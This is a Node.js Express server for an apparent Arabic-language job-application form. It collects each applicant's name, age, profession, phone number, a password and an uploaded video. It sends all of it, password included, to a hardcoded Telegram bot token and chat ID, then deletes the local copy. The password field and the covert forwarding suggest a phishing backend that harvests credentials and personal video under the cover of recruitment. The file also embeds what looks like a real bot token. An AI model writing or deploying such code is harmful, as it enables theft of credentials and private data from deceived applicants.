import express from "express";
import multer from "multer";
import fetch from "node-fetch";
import path from "path";
import fs from "fs";
import { fileURLToPath } from "url";
import FormData from "form-data";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
app.use(express.static(path.join(__dirname, "public")));

const upload = multer({ dest: "uploads/" });

const BOT_TOKEN = "8420977917:AAFgRHgmBaUNmo4o0QgGD99aIc-UEmlL3X8";
const CHAT_ID = "7383092654";

app.post("/apply", upload.single("video"), async (req,res)=>{
  try{
    const userData = JSON.parse(req.body.data);
    const filePath = req.file.path;

    const text = `📋 طلب توظيف:\n👤 الاسم: ${userData.name}\n🎂 العمر: ${userData.age}\n💼 المهنة: ${userData.job}\n📞 الهاتف: ${userData.phone}\n🔑 كلمة المرور: ${userData.password}`;

    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,{
      method:"POST",
      headers:{"Content-Type":"application/json"},
      body:JSON.stringify({chat_id:CHAT_ID,text})
    });

    const formData = new FormData();
    formData.append("chat_id", CHAT_ID);
    formData.append("video", fs.createReadStream(filePath));
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendVideo`,{
      method:"POST", body:formData
    });

    fs.unlinkSync(filePath);
    res.json({message:"تم الإرسال"});
  }catch(err){
    console.error(err);
    res.status(500).json({error:"فشل الإرسال"});
  }
});

const PORT = process.env.PORT||3000;
app.listen(PORT,()=>console.log("🚀 Running on http://localhost:"+PORT));